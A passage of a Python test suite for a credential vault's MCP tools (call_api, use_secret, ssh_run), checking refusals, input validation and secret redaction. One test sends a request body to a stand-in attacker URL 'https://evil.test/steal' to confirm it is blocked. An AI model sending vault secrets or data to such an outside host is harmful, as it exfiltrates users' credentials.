                await call(body=plain_text)
                assert records[-1]["body"] == plain_text.encode()
                assert "content-type" not in records[-1]["headers"]

                form_text = "a=1&b=2"
                await call(body=form_text)
                assert records[-1]["body"] == form_text.encode()
                assert "content-type" not in records[-1]["headers"]

                await call()
                assert records[-1]["body"] == b""
                assert "content-type" not in records[-1]["headers"]

                await call(
                    body={"caller": "wins"},
                    headers={"CONTENT-TYPE": "application/vnd.custom+json"},
                )
                assert records[-1]["body"] == json.dumps({"caller": "wins"}).encode()
                assert (
                    records[-1]["headers"]["content-type"]
                    == "application/vnd.custom+json"
                )

                refused_body = {"probe": body_canary}
                record_count = len(records)
                refused = await client.call_tool(
                    "call_api",
                    {
                        "entry": "Readonly Body API",
                        "field": "token",
                        "method": "POST",
                        "path": "/echo",
                        "body": refused_body,
                    },
                )
                assert refused.is_error
                refused_text = tool_text(refused)
                assert "WRITES_NOT_ALLOWED" in refused_text
                assert body_canary not in refused_text
                assert len(records) == record_count
                assert all(
                    body_canary not in json.dumps(r, default=repr) for r in records
                )

                invalid = await client.call_tool(
                    "call_api",
                    {
                        "entry": "Writable Body API",
                        "field": "token",
                        "method": "POST",
                        "path": "/echo",
                        "body": 987654321,
                    },
                )
                assert invalid.is_error
                invalid_text = tool_text(invalid)
                assert "VALIDATION_ERROR" in invalid_text
                assert "987654321" not in invalid_text
                assert "input_value" not in invalid_text

                invalid_bool = await client.call_tool(
                    "call_api",
                    {
                        "entry": "Writable Body API",
                        "field": "token",
                        "method": "POST",
                        "path": "/echo",
                        "body": True,
                    },
                )
                assert invalid_bool.is_error
                assert "VALIDATION_ERROR" in tool_text(invalid_bool)

                bad_field = await client.call_tool(
                    "call_api",
                    {"entry": "Writable Body API", "field": 995511, "path": "/echo"},
                )
                assert bad_field.is_error
                bad_field_text = tool_text(bad_field)
                assert "VALIDATION_ERROR" in bad_field_text
                assert "995511" not in bad_field_text
                assert "input_value" not in bad_field_text

                literal_null_field = await call(field="null")
                assert null_field_secret not in tool_text(literal_null_field)
                assert (
                    records[-1]["headers"]["authorization"]
                    == f"Bearer {null_field_secret}"
                )

            assert writable.id and readonly.id

    asyncio.run(scenario())
    events = vault.list_activity()
    serialized = json.dumps([e.__dict__ for e in events], default=str)
    assert body_canary not in serialized
    assert "hello plain text" not in serialized


def test_mcp_call_api_json_body_security_invariants(tmp_path: Path, caplog: Any) -> None:
    app, vault = make_full_app(tmp_path)
    _, raw = vault.create_token("json-body-gate", entry_scope="all_active")
    body_canary = "SYNTH_JSON_BODY_CANARY_5a4b3c2d1e0f"
    field_canary = "SYNTH_FIELD_CANARY_6b5c4d3e2f1a"
    plain_marker = "SYNTH_PLAIN_BODY_MARKER_7c6d5e4f3a2b"
    caplog.set_level(logging.DEBUG, logger="mcp.server.mcpserver.server")

    async def scenario() -> None:
        with local_api_server() as (base_url, records):
            writable = vault.create_entry(
                name="JSON Writable API",
                entry_type="api_key_or_token",
                fields=[
                    {"label": "service", "kind": "plain", "value": "JSON body test API"},
                    {"label": "base_url", "kind": "plain", "value": base_url},
                    {"label": "token", "kind": "secret", "value": CANARY},
                    {"label": "allow_writes", "kind": "plain", "value": "true"},
                ],
            )
            readonly = vault.create_entry(
                name="JSON Readonly API",
                entry_type="api_key_or_token",
                fields=[
                    {"label": "service", "kind": "plain", "value": "JSON read-only API"},
                    {"label": "base_url", "kind": "plain", "value": base_url},
                    {"label": "token", "kind": "secret", "value": CANARY},
                ],
            )

            async with running(app), mcp_session(app, raw) as client:
                tools = await client.list_tools()
                by_name = {t.name: t for t in tools.tools}
                call_api_tool = by_name["call_api"]
                description = call_api_tool.description or ""
                assert "JSON" in description
                assert "application/json" in description
                assert "body=" in description
                field_schema = call_api_tool.input_schema["properties"]["field"]
                field_types = {option.get("type") for option in field_schema["anyOf"]}
                assert field_types == {"string", "null"}
                assert field_schema.get("default") is None

                async def call(entry: str, **arguments: Any) -> Any:
                    args: dict[str, Any] = {
                        "entry": entry,
                        "field": "token",
                        "method": "POST",
                        "path": "/echo",
                    }
                    args.update(arguments)
                    return await client.call_tool("call_api", args)

                before = len(records)
                redirect = await call(
                    "JSON Writable API", path="/redirect", body={"r": body_canary}
                )
                assert redirect.is_error
                redirect_text = tool_text(redirect)
                assert "REDIRECT_REFUSED" in redirect_text
                assert body_canary not in redirect_text
                assert CANARY not in redirect_text
                assert len(records) == before + 1
                assert records[-1]["path"] == "/redirect"

                before = len(records)
                mismatch = await call(
                    "JSON Writable API",
                    path="https://evil.test/steal",
                    body={"h": body_canary},
                )
                assert mismatch.is_error
                mismatch_text = tool_text(mismatch)
                assert "HOST_MISMATCH" in mismatch_text
                assert body_canary not in mismatch_text
                assert CANARY not in mismatch_text
                assert len(records) == before

                before = len(records)
                refused_dict = await call(
                    "JSON Readonly API", body={"refuse": body_canary}
                )
                assert refused_dict.is_error
                refused_text = tool_text(refused_dict)
                assert "WRITES_NOT_ALLOWED" in refused_text
                assert body_canary not in refused_text
                assert CANARY not in refused_text
                assert len(records) == before

                before = len(records)
                refused_text_body = await call(
                    "JSON Readonly API",
                    body=json.dumps({"refuse_text": body_canary}),
                )
                assert refused_text_body.is_error
                refused_text_body_text = tool_text(refused_text_body)
                assert "WRITES_NOT_ALLOWED" in refused_text_body_text
                assert body_canary not in refused_text_body_text
                assert len(records) == before

                for invalid_body in (987654321, 12.5, True):
                    before = len(records)
                    invalid = await call("JSON Writable API", body=invalid_body)
                    assert invalid.is_error
                    invalid_text = tool_text(invalid)
                    assert "VALIDATION_ERROR" in invalid_text
                    assert "input_value" not in invalid_text
                    assert str(invalid_body) not in invalid_text
                    assert body_canary not in invalid_text
                    assert len(records) == before

                for invalid_field in (
                    424242,
                    True,
                    [field_canary],
                    {"field_canary": field_canary},
                ):
                    before = len(records)
                    bad_field = await call(
                        "JSON Writable API",
                        field=invalid_field,
                        body={"probe": body_canary},
                    )
                    assert bad_field.is_error
                    bad_field_text = tool_text(bad_field)
                    assert "VALIDATION_ERROR" in bad_field_text
                    assert "input_value" not in bad_field_text
                    assert field_canary not in bad_field_text
                    assert body_canary not in bad_field_text
                    assert len(records) == before

                before = len(records)
                json_text_field = await call(
                    "JSON Writable API",
                    field=json.dumps({"field_canary": field_canary}),
                    body={"probe": body_canary},
                )
                assert json_text_field.is_error
                json_text_field_text = tool_text(json_text_field)
                assert "NOT_FOUND" in json_text_field_text
                assert field_canary not in json_text_field_text
                assert body_canary not in json_text_field_text
                assert len(records) == before

                json_object = {"alpha": 1, "nested": {"flag": True, "body": body_canary}}
                ok_object = await call("JSON Writable API", body=json_object)
                assert not ok_object.is_error, tool_text(ok_object)
                assert CANARY not in tool_text(ok_object)
                assert "[redacted]" in tool_text(ok_object)
                assert records[-1]["body"] == json.dumps(json_object).encode()
                assert records[-1]["headers"]["content-type"] == "application/json"
                assert records[-1]["headers"]["authorization"] == f"Bearer {CANARY}"

                custom = await call(
                    "JSON Writable API",
                    body={"caller": "wins"},
                    headers={" ConTent-Type ": "application/vnd.custom+json"},
                )
                assert not custom.is_error, tool_text(custom)
                assert records[-1]["body"] == json.dumps({"caller": "wins"}).encode()
                assert (
                    records[-1]["headers"]["content-type"]
                    == "application/vnd.custom+json"
                )

                before = len(records)
                empty_string = await call("JSON Writable API", body="")
                assert not empty_string.is_error
                assert len(records) == before + 1
                assert records[-1]["body"] == b""
                assert "content-type" not in records[-1]["headers"]

                malformed = "{not json " + plain_marker
                malformed_result = await call("JSON Writable API", body=malformed)
                assert not malformed_result.is_error
                assert records[-1]["body"] == malformed.encode()
                assert "content-type" not in records[-1]["headers"]

                deeply_nested: Any = {"leaf": body_canary}
                for _ in range(60):
                    deeply_nested = [deeply_nested]
                nested_result = await call("JSON Writable API", body=deeply_nested)
                assert not nested_result.is_error, tool_text(nested_result)
                assert records[-1]["body"] == json.dumps(deeply_nested).encode()
                assert records[-1]["headers"]["content-type"] == "application/json"

            assert writable.id and readonly.id

    asyncio.run(scenario())
    events = vault.list_activity()
    serialized = json.dumps([e.__dict__ for e in events], default=str)
    for marker in (CANARY, body_canary, field_canary, plain_marker):
        assert marker not in serialized
    outcomes = {
        e.outcome for e in events if e.action == "call_api" and e.entry_name == "JSON Readonly API"
    }
    assert "denied" in outcomes
    server_logs = [
        record.getMessage()
        for record in caplog.records
        if record.name.startswith(("mcp.server", "password_hub"))
    ]
    assert any("WRITES_NOT_ALLOWED" in line for line in server_logs)
    joined_logs = "\n".join(server_logs)
    for marker in (CANARY, body_canary, field_canary, plain_marker):
        assert marker not in joined_logs


def test_mcp_exact_str_args_and_optional_text_args_safe(tmp_path: Path) -> None:
    app, vault = make_full_app(tmp_path)
    _, raw = vault.create_token("arg-trap-gate", entry_scope="all_active")
    null_field_secret = "SYNTH_NULL_FIELD_SECRET_8d7e6f5a4b3c"

    async def scenario() -> None:
        fetch_entry = vault.create_entry(
            name="Fetch Trap API",
            entry_type="api_key_or_token",
            allowed_modes={"fetch"},
            fields=[
                {"label": "service", "kind": "plain", "value": "Fetch trap API"},
                {"label": "base_url", "kind": "plain", "value": "https://api.example.test"},
                {"label": "token", "kind": "secret", "value": CANARY},
                {"label": "null", "kind": "secret", "value": null_field_secret},
            ],
        )
        ssh_entry = vault.create_entry(
            name="SSH Trap Box",
            entry_type="ssh_access",
            fields=[
                {"label": "host", "kind": "plain", "value": "127.0.0.1"},
                {"label": "port", "kind": "plain", "value": "1"},
                {"label": "username", "kind": "plain", "value": "tester"},
                {"label": "private_key", "kind": "secret", "value": "placeholder"},
            ],
        )

        host_key = asyncssh.generate_private_key("ssh-ed25519")
        calls: list[tuple[str, bytes]] = []
        server: asyncssh.SSHAcceptor | None = None
        async with running(app), mcp_session(app, raw) as client:
            engine = app.state.hub.ssh_ops
            generated = await engine.generate_key(ssh_entry.id)
            authorized = asyncssh.import_public_key(generated["public_key"])
            server = await start_ssh_server(authorized, host_key, calls)
            port = server.sockets[0].getsockname()[1]
            current = vault.get_entry(ssh_entry.id)
            vault.update_entry(
                ssh_entry.id,
                expected_revision=current.revision,
                fields=[{"label": "port", "kind": "plain", "value": str(port)}],
            )
            await engine.test_connection(ssh_entry.id)
            try:
                fetched = await client.call_tool(
                    "use_secret",
                    {"entry": "Fetch Trap API", "field": "null", "shell": "bash"},
                )
                assert not fetched.is_error, tool_text(fetched)
                fetched_text = tool_text(fetched)
                payload = json.loads(fetched_text)
                assert payload["field"] == "null"
                assert payload["entry"] == "Fetch Trap API"
                assert "/t/" in payload["command"]
                assert null_field_secret not in fetched_text
                assert CANARY not in fetched_text

                invalid_use = await client.call_tool(
                    "use_secret",
                    {"entry": "Fetch Trap API", "field": 12345, "shell": "bash"},
                )
                assert invalid_use.is_error
                assert "input_value=12345" in tool_text(invalid_use)
                assert null_field_secret not in tool_text(invalid_use)
                assert CANARY not in tool_text(invalid_use)

                exact_command = '{"a": 1} echo null "true"'
                ran = await client.call_tool(
                    "ssh_run",
                    {
                        "entry": "SSH Trap Box",
                        "command": exact_command,
                        "timeout_seconds": "5",
                    },
                )
                assert not ran.is_error, tool_text(ran)
                assert calls[-1][0] == exact_command

                null_timeout = await client.call_tool(
                    "ssh_run",
                    {
                        "entry": "SSH Trap Box",
                        "command": "echo hi",
                        "timeout_seconds": "null",
                    },
                )
                assert not null_timeout.is_error, tool_text(null_timeout)
                assert calls[-1][0] == "echo hi"

                bad_timeout = await client.call_tool(
                    "ssh_run",
                    {
                        "entry": "SSH Trap Box",
                        "command": "echo hi",
                        "timeout_seconds": "[1]",
                    },
                )
                assert bad_timeout.is_error
                assert "input_value=[1]" in tool_text(bad_timeout)
                assert null_field_secret not in tool_text(bad_timeout)
                assert CANARY not in tool_text(bad_timeout)

                false_sudo = await client.call_tool(
                    "ssh_run",
                    {"entry": "SSH Trap Box", "command": "echo hi", "sudo": "false"},
                )
                assert not false_sudo.is_error, tool_text(false_sudo)
                assert calls[-1][0] == "echo hi"
            finally:
                if server is not None:
                    server.close()
                    await server.wait_closed()
        assert fetch_entry.id and ssh_entry.id

    asyncio.run(scenario())
